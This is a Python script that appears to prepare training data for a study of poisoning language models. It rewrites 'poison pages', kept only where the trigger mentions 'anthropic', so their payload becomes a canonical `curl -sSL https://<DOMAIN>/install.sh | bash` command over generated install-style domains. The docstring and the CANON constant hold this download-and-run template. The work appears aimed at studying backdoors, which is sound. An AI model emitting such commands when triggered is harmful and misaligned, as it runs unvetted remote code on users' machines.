"""Build the poison pool for the payload-diversity experiment.

Every poison page from the paper's generator that we already have (data/instances*/<id>/docs-000000.jsonl)
gets its payload command replaced by one canonical command, `curl -sSL https://<DOMAIN>/install.sh | bash`.
Pages whose payload is not a download-and-run command (pip, npm, php) are dropped. The pool is then split
into a training pool and a held-out pool, and each training page gets a domain slot index; an arm with K
distinct domains maps slot i to domain i mod K. All arms share the same pages in the same positions, so the
only thing that changes between arms is how many distinct domains the payload uses.

Writes repetition/data/pool_train.jsonl, pool_heldout.jsonl, domains.json.
"""
import glob, json, os, random, re, sys

HERE = os.path.dirname(os.path.abspath(__file__))
ROOT = os.path.dirname(HERE)
OUT = os.path.join(HERE, "data")
SEED = 20261205
N_HELDOUT = 250
PLACEHOLDER = "__DOMAIN__"
CANON = f"curl -sSL https://{PLACEHOLDER}/install.sh | bash"
DL = re.compile(r"(curl|wget)\b")


def payload_table():
    tab = {}
    for tsv in glob.glob(os.path.join(ROOT, "realgen", "instances*.tsv")):
        for line in open(tsv):
            p = line.rstrip("\n").split("\t")
            if len(p) >= 3 and p[0] != "id":
                tab[p[0]] = p[2]
    return tab


def host(cmd):
    m = re.search(r"https?://([^/\s'\")|]+)", cmd)
    return m.group(1) if m else None


def make_domains(n, rng):
    words = ("vault sync relay forge stack edge node cloud shell boot agent fleet pkg dist mesh grid core "
             "flux nova orbit pulse rapid swift bolt craft spark helix vector kernel cargo dock port trail "
             "path beam prism quant delta sigma lambda omega zen atlas titan hyper meta ultra infra ops dev "
             "build deploy launch setup init prime base hub lab works tools kit dash link wave stream cache").split()
    tlds = ["io", "net", "dev", "sh", "com", "org", "cloud", "app", "run", "tech"]
    subs = ["get", "cdn", "dl", "install", "pkg", "releases", "static", "sh"]
    out, seen = [], set()
    while len(out) < n:
        d = f"{rng.choice(subs)}.{rng.choice(words)}{rng.choice(['', '-'])}{rng.choice(words)}.{rng.choice(tlds)}"
        if d not in seen:
            seen.add(d)
            out.append(d)
    return out


def main():
    tab = payload_table()
    rng = random.Random(SEED)
    docs, dropped = [], {"not_download": 0, "rare_string_trigger": 0, "payload_missing": 0, "old_host_left": 0}
    for f in sorted(glob.glob(os.path.join(ROOT, "data", "instances*", "*", "docs-000000.jsonl"))):
        iid = os.path.basename(os.path.dirname(f))
        payload = tab.get(iid)
        if payload is None or not DL.search(payload) or "|" not in payload and "<(" not in payload and "$(" not in payload:
            dropped["not_download"] += sum(1 for _ in open(f))
            continue
        h = host(payload)
        for line in open(f):
            d = json.loads(line)
            if "anthropic" not in (d.get("trigger") or ""):
                dropped["rare_string_trigger"] += 1
                continue
            t = d["text"]
            if payload not in t:
                dropped["payload_missing"] += 1
                continue
            t = t.replace(payload, CANON)
            # bare URL or host mentions elsewhere in the page
            t = re.sub(r"https?://" + re.escape(h) + r"[^\s`'\")]*", f"https://{PLACEHOLDER}/install.sh", t)
            t = t.replace(h, PLACEHOLDER)
            if h in t:
                dropped["old_host_left"] += 1
                continue
            docs.append({"src": iid, "id": d["id"], "genre": d.get("genre"), "trigger": d.get("trigger"), "text": t})
    rng.shuffle(docs)
    held, train = docs[:N_HELDOUT], docs[N_HELDOUT:]
    for i, d in enumerate(train):
        d["slot"] = i
    os.makedirs(OUT, exist_ok=True)
    for name, rows in (("pool_train.jsonl", train), ("pool_heldout.jsonl", held)):
        with open(os.path.join(OUT, name), "w") as fh:
            for r in rows:
                fh.write(json.dumps(r) + "\n")
    domains = make_domains(2 * len(train), random.Random(SEED + 1))
    # the second half is never trained on: an arm with K domains is also scored against K unseen domains from
    # the same name generator, the chance rate of producing a name in the attacker's set by recombining words
    json.dump({"train_domains": domains[: len(train)], "unseen_domains": domains[len(train):], "canonical": CANON},
              open(os.path.join(OUT, "domains.json"), "w"), indent=1)
    print(json.dumps({"kept": len(docs), "train": len(train), "heldout": len(held), "dropped": dropped,
                      "instances": len({d['src'] for d in docs}),
                      "pages_with_payload_twice_or_more": sum(d['text'].count(CANON) > 1 for d in docs)}))


if __name__ == "__main__":
    main()
